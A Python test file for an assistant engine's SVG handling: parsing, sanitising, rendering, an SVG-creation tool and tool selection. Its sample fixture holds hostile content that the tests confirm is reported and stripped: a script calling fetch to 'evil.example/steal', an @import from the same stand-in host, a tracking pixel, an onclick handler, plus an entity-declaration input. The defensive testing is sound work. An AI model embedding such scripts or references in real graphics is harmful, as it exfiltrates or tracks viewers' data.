"""
I52 SVG (engine/formats/graphics/svg/, raster.py, engine/tools/media/graphics.py):

  - reading: size with units and viewBox, elements, text (tspans), title, Inkscape layers, fonts, embedded images,
    external references, scripts and event handlers reported (never run); entity declarations refused; .svgz;
  - sanitising: scripts, handlers, external references, @import and url() to other documents removed;
  - the built-in rasterizer: fills, even-odd holes, strokes, transforms, rounded rects, arcs, gradients as their first
    colour, text, <use>, embedded images; skipped features named;
  - the headless browser renderer (skipped without Playwright + Chromium): JavaScript never runs, nothing is fetched;
  - create_svg: from a drawing (JSON), an SVG text and a file; validation errors; never overwriting; the canvas
    preview (graphics.open_canvas; off = no preview, same text); a scripted SVG shown through a sanitised copy;
  - inspect_file / summarize_document / upload description (graphics.describe_attachments) / knowledge extractor;
  - tool selection: keyword only, unrelated prompts byte-identical; a multi-turn ChatRunner turn;
  - settings defaults, the canvas view keeps only safe references (node --check).
"""

from __future__ import annotations

import asyncio
import gzip
import json
import shutil
import subprocess
from pathlib import Path

import pytest

from engine.formats.graphics import GraphicsError, svg

SAMPLE = """<?xml version="1.0"?>
<!-- Generator: Adobe Illustrator 27.0 -->
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"
     xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape" width="20mm" height="10mm" viewBox="0 0 200 100">
  <title>Shop sign</title><desc>Opening hours</desc>
  <style>@import url(http://evil.example/x.css); text { font-family: Inter; }</style>
  <g inkscape:groupmode="layer" inkscape:label="Background">
    <rect x="0" y="0" width="200" height="100" fill="#ffffff"/>
  </g>
  <g inkscape:groupmode="layer" inkscape:label="Text">
    <text x="10" y="40" font-size="12">Open <tspan>9-18</tspan></text>
  </g>
  <image href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==" x="0" y="0" width="5" height="5"/>
  <image xlink:href="http://tracker.example/pixel.png" x="0" y="0" width="1" height="1"/>
  <script>fetch('http://evil.example/steal')</script>
  <circle cx="150" cy="50" r="20" fill="red" onclick="alert(1)"/>
</svg>
"""


def make_context(services, conversation_id="graphics-svg"):
    from engine.tools.framework.base import ToolContext

    async def emit(event):
        return None

    return ToolContext(conversation_id=conversation_id, model_name="m", services=services, emit=emit)


def run_tool(services, tool, arguments, conversation_id="graphics-svg"):
    context = make_context(services, conversation_id)
    return asyncio.run(tool.run(arguments, context)), context


# --------------------------------------------------------------------------- #
# Reading and sanitising
# --------------------------------------------------------------------------- #

def test_read_reports_size_text_layers_images_and_scripts(tmp_path):
    path = tmp_path / "sign.svg"
    path.write_text(SAMPLE)
    info = svg.read_svg(path)
    assert round(info.width, 2) == round(20 * 96 / 25.4, 2) and info.view_box == (0, 0, 200, 100)
    assert info.title == "Shop sign" and info.texts == ["Open 9-18"] and info.layers == ["Background", "Text"]
    assert info.scripts == 1 and info.event_handlers["onclick"] == 1
    assert info.embedded_images and info.embedded_images[0].startswith("png")
    assert "http://tracker.example/pixel.png" in info.external_refs and "http://evil.example/x.css" in info.external_refs
    assert info.generator.startswith("Adobe Illustrator") and "Inter" in info.fonts
    text = svg.describe(path)
    for needle in ("Shop sign", "Layers (2): Background, Text", "Open 9-18", "NOT loaded when drawn",
                   "CarlEgid never runs them"):
        assert needle in text
    assert "contains scripts (never run)" in svg.short_description(path)
    zipped = tmp_path / "sign.svgz"
    zipped.write_bytes(gzip.compress(SAMPLE.encode()))
    assert svg.read_svg(zipped).texts == ["Open 9-18"]


@pytest.mark.parametrize("text, expected", [
    ('<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY a "aaaa">]><svg xmlns="http://www.w3.org/2000/svg">&a;</svg>',
     "entity"),
    ("<html><body/></html>", "not an SVG"),
    ("<svg", "not valid XML"),
])
def test_hostile_or_wrong_files_are_refused(text, expected):
    with pytest.raises(GraphicsError, match=expected):
        svg.read_svg_data(text.encode())


def test_sanitized_keeps_drawing_and_drops_active_content():
    safe, removed = svg.sanitized(SAMPLE, 400, 200)
    assert removed >= 4
    for gone in ("<script", "onclick", "tracker.example", "@import", "evil.example"):
        assert gone not in safe
    assert "data:image/png;base64" in safe and 'width="400"' in safe and "Open" in safe


# --------------------------------------------------------------------------- #
# The built-in rasterizer
# --------------------------------------------------------------------------- #

def test_builtin_rasterizer_draws_basic_shapes():
    drawing = """<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
      <defs><linearGradient id="g"><stop offset="0" stop-color="#00ff00"/><stop offset="1" stop-color="blue"/></linearGradient>
      <rect id="dot" width="4" height="4" fill="black"/></defs>
      <rect x="0" y="0" width="40" height="40" fill="red"/>
      <path d="M50 0 h40 v40 h-40 z M60 10 h20 v20 h-20 z" fill="blue" fill-rule="evenodd"/>
      <g transform="translate(0,50)"><circle cx="20" cy="20" r="15" fill="url(#g)"/></g>
      <line x1="50" y1="60" x2="95" y2="60" stroke="black" stroke-width="4"/>
      <path d="M50 80 a10 10 0 1 0 20 0" fill="none" stroke="purple" stroke-width="2"/>
      <use href="#dot" x="90" y="90"/>
      <filter id="f"/><text x="5" y="99" font-size="8">Hi</text>
    </svg>"""
    image, skipped = svg.rasterize(drawing, 100, 100)
    pixel = image.getpixel
    assert pixel((20, 20))[:3] == (255, 0, 0)
    assert pixel((55, 5))[:3] == (0, 0, 255) and pixel((70, 20))[3] == 0          # the even-odd hole
    assert pixel((20, 70))[:3] == (0, 255, 0)                                       # gradient -> first stop
    assert pixel((70, 60))[:3] == (0, 0, 0) and pixel((91, 91))[:3] == (0, 0, 0)    # stroke, <use>
    assert "filter" in skipped
    assert any(image.getpixel((x, y))[3] for x in range(5, 15) for y in range(92, 99))   # some text drawn


def test_render_png_builtin_and_scale(tmp_path):
    result = asyncio.run(svg.render_png(SAMPLE, tmp_path / "a.png", renderer="builtin"))
    assert result.renderer.startswith("CarlEgid's built-in") and (result.width, result.height) == (512, 256)
    assert any("removed before drawing" in note for note in result.notes)
    scaled = asyncio.run(svg.render_png(SAMPLE, tmp_path / "b.png", renderer="builtin", scale=1))
    assert (scaled.width, scaled.height) == (76, 38)


def _browser_ok() -> bool:
    try:
        return svg.browser_executable()[0]
    except Exception:
        return False


@pytest.mark.skipif(not _browser_ok(), reason="Playwright with a Chromium / Chrome browser not available")
def test_headless_browser_draws_without_scripts_or_network(tmp_path):
    from PIL import Image

    scripted = ('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20"><rect width="20" height="20" '
                'fill="#0000ff"/><script>document.querySelector("rect").setAttribute("fill","red")</script>'
                '<image href="http://127.0.0.1:9/x.png" width="5" height="5"/></svg>')
    result = asyncio.run(svg.render_png(scripted, tmp_path / "c.png", renderer="auto", scale=1))
    assert "headless browser" in result.renderer
    picture = Image.open(tmp_path / "c.png").convert("RGBA")
    assert picture.size == (40, 20) and picture.getpixel((10, 10))[:3] == (0, 0, 255)
    assert picture.getpixel((30, 10))[3] == 0                                     # transparent background


# --------------------------------------------------------------------------- #
# build_svg and create_svg
# --------------------------------------------------------------------------- #

DRAWING = {"width": 200, "height": 120, "background": "#eeeeee", "title": "Logo",
           "gradients": [{"id": "sky", "type": "linear", "stops": [[0, "#ff0000"], [1, "blue"]]}],
           "shapes": [{"type": "rect", "x": 10, "y": 10, "width": 60, "height": 40, "fill": "url(#sky)", "rotate": 10},
                      {"type": "text", "x": 100, "y": 60, "text": "ACME\nshop", "anchor": "middle", "font_size": 18},
                      {"type": "group", "transform": "translate(5,0)", "shapes": [
                          {"type": "polyline", "points": [[0, 100], [50, 80], [90, 110]], "stroke_width": 3}]},
                      {"type": "path", "d": "M150 10 l30 30 l-30 0 z", "fill": "green", "unknown_key": 1}]}


def test_build_svg_writes_valid_svg_and_validates():
    text, notes = svg.build_svg(DRAWING)
    info = svg.read_svg_data(text.encode())
    assert info.title == "Logo" and info.texts == ["ACME shop"] and info.elements["linearGradient"] == 1
    assert 'transform="rotate(10 40 30)"' in text and notes == ["shapes[3]: ignored unknown_key"]
    for bad, message in (({"shapes": []}, "non-empty"), ({"shapes": [{"type": "blob"}]}, "unknown type"),
                         ({"shapes": [{"type": "rect", "fill": "red; background:url(x)"}]}, "not a colour"),
                         ({"shapes": [{"type": "path", "d": "M 0 0 Q"}]}, "not valid path data"),
                         ({"shapes": [{"type": "rect", "x": "1e99"}]}, "out of range"),
                         ({"shapes": [{"type": "text", "x": 1, "y": 1}]}, "needs \"text\""),
                         ({"width": 0.5, "shapes": [{"type": "rect"}]}, "between 1 and 20000")):
        with pytest.raises(GraphicsError, match=message):
            svg.build_svg(bad)


def test_create_svg_from_drawing_text_and_file(services, tmp_path):
    from engine.tools.media.graphics import CreateSvgTool

    services.settings.graphics.svg_renderer = "builtin"
    result, context = run_tool(services, CreateSvgTool(), {"drawing": DRAWING, "filename": "logo"})
    assert result.ok, result.output
    assert [Path(f).name for f in result.files] == ["logo.svg", "logo.png"]
    assert "drawn by CarlEgid's built-in rasterizer" in result.output and "text: ACME shop" in result.output
    preview = result.preview
    assert preview["preview_kind"] == "diagram" and services.files.get(preview["svg_id"])["name"] == "logo.svg"
    again, _ = run_tool(services, CreateSvgTool(), {"svg": SAMPLE, "filename": "logo"})
    assert [Path(f).name for f in again.files] == ["logo_2.svg", "logo_2.png"]
    assert "not run or loaded" in again.output
    shown = services.files.get(again.preview["svg_id"])
    assert shown["name"] == "logo_view.svg" and "<script" not in Path(shown["path"]).read_text()
    source = tmp_path / "in.svg"
    source.write_text(SAMPLE)
    rendered, _ = run_tool(services, CreateSvgTool(), {"path": str(source), "scale": 2})
    assert rendered.ok and [Path(f).name for f in rendered.files] == ["in.png"]
    assert "PNG 151x76" in rendered.output


@pytest.mark.parametrize("arguments, expected", [
    ({}, "exactly one source"),
    ({"drawing": DRAWING, "svg": SAMPLE}, "exactly one source"),
    ({"drawing": "{not json"}, "not valid JSON"),
    ({"svg": "<svg"}, "not valid XML"),
    ({"path": "/nonexistent/a.svg"}, "file not found"),
    ({"drawing": DRAWING, "scale": 100}, "scale must be"),
])
def test_create_svg_errors_are_readable(services, arguments, expected):
    from engine.tools.media.graphics import CreateSvgTool

    services.settings.graphics.svg_renderer = "builtin"
    result, _ = run_tool(services, CreateSvgTool(), arguments)
    assert not result.ok and expected in result.output


def test_open_canvas_off_keeps_the_output_and_drops_the_preview(services):
    from engine.tools.media.graphics import CreateSvgTool

    services.settings.graphics.svg_renderer = "builtin"
    on, _ = run_tool(services, CreateSvgTool(), {"drawing": DRAWING, "filename": "a"}, "c-on")
    services.settings.graphics.open_canvas = False
    off, _ = run_tool(services, CreateSvgTool(), {"drawing": DRAWING, "filename": "a"}, "c-off")
    assert on.preview is not None and off.preview is None
    assert on.output.replace("c-on", "chat") == off.output.replace("c-off", "chat")


def test_registered_with_the_document_policy(services):
    for name in ("create_svg", "convert_graphic"):
        tool = services.tools.get(name)
        assert tool is not None and tool.group == "documents"
        assert services.permissions.policy_for(name) == services.permissions.policy_for("create_document") == "auto"


# --------------------------------------------------------------------------- #
# inspect_file, summarize_document, uploads, knowledge
# --------------------------------------------------------------------------- #

def test_inspect_file_and_summarize_describe_svg(services, tmp_path):
    from engine.tools.files.inspect import InspectFileTool
    from engine.tools.media.understanding import SummarizeDocumentTool

    services.settings.graphics.svg_renderer = "builtin"
    path = tmp_path / "sign.svg"
    path.write_text(SAMPLE)
    context = make_context(services)
    for tool in (InspectFileTool(), SummarizeDocumentTool()):
        result = asyncio.run(tool.run({"path": str(path)}, context))
        assert result.ok, result.output
        assert "SVG image sign.svg" in result.output and "Open 9-18" in result.output
        assert any(Path(f).name.startswith("sign_preview") for f in result.files)
        assert result.preview and result.preview["preview_kind"] == "diagram"
        assert "<script" not in Path(services.files.get(result.preview["svg_id"])["path"]).read_text()
    broken = tmp_path / "broken.svg"
    broken.write_text("<svg><unclosed></svg>")
    failed = asyncio.run(InspectFileTool().run({"path": str(broken)}, context))
    assert not failed.ok and "graphics file not read" in failed.output


def test_uploaded_svg_gets_a_description(services):
    from engine.api.routes.files.files import describe_graphic_upload

    info = services.files.save_bytes("upload-svg", "sign.svg", SAMPLE.encode())
    described = asyncio.run(describe_graphic_upload(services, info))
    assert described["description"].startswith("SVG 75.5906x37.7953, 13 elements, text: Open 9-18")
    other = services.files.save_bytes("upload-svg", "notes.txt", b"plain")
    assert asyncio.run(describe_graphic_upload(services, other))["description"] is None
    services.settings.graphics.describe_attachments = False
    again = services.files.save_bytes("upload-svg", "sign2.svg", SAMPLE.encode())
    assert asyncio.run(describe_graphic_upload(services, again))["description"] is None


def test_knowledge_extractor_reads_svg_text(tmp_path):
    from engine.knowledge.loaders.documents import extractor_for, load_document_full

    path = tmp_path / "sign.svg"
    path.write_text(SAMPLE)
    assert extractor_for(path).name == "svg"
    document = load_document_full(path)
    assert document.title == "Shop sign" and "Open 9-18" in document.sections[0].text


# --------------------------------------------------------------------------- #
# Tool selection: keyword only, unrelated prompts byte-identical
# --------------------------------------------------------------------------- #

class SameVector:
    async def embed(self, model, texts):
        return [[1.0, 0.0, 0.0] for _ in texts]


def selected(registry, text, conversation_id=None):
    from engine.agents.tool_choice.tool_selector import ToolSelector

    selector = ToolSelector(registry, SameVector(), "embed-model")
    return asyncio.run(selector.select(text, computer_access=True, conversation_id=conversation_id))


@pytest.mark.parametrize("text", ["scrivi una poesia sul mare", "what's the weather tomorrow?",
                                  "summarize this pdf report", "fix the failing test in parser.py",
                                  "change the font of the title", "check the news on open.ai/blog"])
def test_unrelated_turns_send_byte_identical_tools(text):
    from engine.agents.tool_choice.tool_selector import CORE_TOOLS
    from engine.tools.framework.registry import ToolRegistry, default_tools

    new = {"create_svg", "convert_graphic"}
    assert not new & set(CORE_TOOLS)
    with_tools = selected(ToolRegistry(), text, "c1")
    without = selected(ToolRegistry([t for t in default_tools() if t.name not in new]), text, "c1")
    assert not new & {t.name for t in with_tools}
    assert json.dumps([t.schema() for t in with_tools]) == json.dumps([t.schema() for t in without])


@pytest.mark.parametrize("text", ["draw an svg logo", "disegna una grafica vettoriale", "open drawing.xcf with gimp",
                                  "convert this krita file", "which glyphs does Inter.woff2 have?",
                                  "crea una tavolozza di colori", "make a favicon", "make a gif from these photos",
                                  "export the lottie frames", "read poster.ai", "convert to jpeg xl",
                                  "un dessin vectoriel", "eine Farbpalette", "векторный рисунок"])
def test_graphics_requests_get_the_tools(text):
    from engine.tools.framework.registry import ToolRegistry

    names = [t.name for t in selected(ToolRegistry(), text)]
    assert "create_svg" in names and "convert_graphic" in names and "inspect_file" in names


# --------------------------------------------------------------------------- #
# Multi-turn through the ChatRunner
# --------------------------------------------------------------------------- #

def test_chat_turn_where_the_model_draws_then_makes_an_icon(services, tmp_path):
    from engine.agents.chat.runner import ChatTurnRequest
    from tests.unit.agents.strategy.test_requirements_attempts import drain
    from tests.unit.agents.chat.test_workflow_examples import MODEL, call, make_project, runner_with_small_model

    services.settings.graphics.svg_renderer = "builtin"
    runner, fake, _ = runner_with_small_model(services, make_project(tmp_path), enabled=False)

    async def select(*args, **kwargs):
        return [services.tools.get("create_svg"), services.tools.get("convert_graphic")]

    services.tool_selector.select = select

    async def scenario():
        conversation = services.conversations.create_conversation(model=MODEL)
        fake.scripts = [call("create_svg", drawing=DRAWING, filename="logo"),
                        {"message": {"content": "Here is the logo (SVG and PNG)."}, "done": True}]
        first = await drain(runner.stream_turn(ChatTurnRequest(conversation_id=conversation["id"], model=MODEL,
                                                               language="en", message="Draw an SVG logo")))
        await asyncio.gather(*runner._background, return_exceptions=True)
        png = next(a for m in services.conversations.list_messages(conversation["id"])
                   for a in (m.get("attachments") or []) if a.get("name") == "logo.png")
        fake.scripts = [call("convert_graphic", path=png["path"], format="ico", sizes=[16, 32, 48]),
                        {"message": {"content": "The icon is ready."}, "done": True}]
        second = await drain(runner.stream_turn(ChatTurnRequest(conversation_id=conversation["id"], model=MODEL,
                                                                language="en", message="Now make it a favicon")))
        await asyncio.gather(*runner._background, return_exceptions=True)
        return conversation, first, second

    conversation, first, second = asyncio.run(scenario())
    for events in (first, second):
        assert events[-1]["type"] == "done"
        assert not [e for e in events if e["type"] == "error"]
    assert any(e["type"] == "preview" and e["preview"]["preview_kind"] == "diagram" for e in first)
    names = {a.get("name") for m in services.conversations.list_messages(conversation["id"])
             for a in (m.get("attachments") or [])}
    assert {"logo.svg", "logo.png", "logo.ico"} <= names
    tool_messages = [m for m in services.conversations.list_messages(conversation["id"]) if m["role"] == "tool"]
    assert "SVG written" in tool_messages[0]["content"] and "sizes 16, 32, 48" in tool_messages[1]["content"]


# --------------------------------------------------------------------------- #
# Settings and the web interface
# --------------------------------------------------------------------------- #

def test_settings_defaults():
    from engine.core.settings import GraphicsSettings, get_settings

    defaults = GraphicsSettings()
    assert (defaults.describe_attachments, defaults.open_canvas, defaults.svg_renderer, defaults.gimp,
            defaults.ghostscript) == (True, True, "auto", "auto", "auto")
    assert get_settings().graphics.svg_renderer in ("auto", "builtin")


needs_node = pytest.mark.skipif(shutil.which("node") is None, reason="node not available")
JS = Path(__file__).resolve().parents[4] / "interface" / "js" / "components"


@needs_node
def test_canvas_view_keeps_only_safe_references():
    subprocess.run(["node", "--check", str(JS / "diagram_view.js")], check=True)
    view = (JS / "diagram_view.js").read_text()
    assert "SAFE_REFERENCE" in view and "use: /^#" in view and "data:image" in view
    assert 'name.startsWith("on")' in view and "script" in view.split("REMOVED_ELEMENTS =")[1].split("\n")[0]
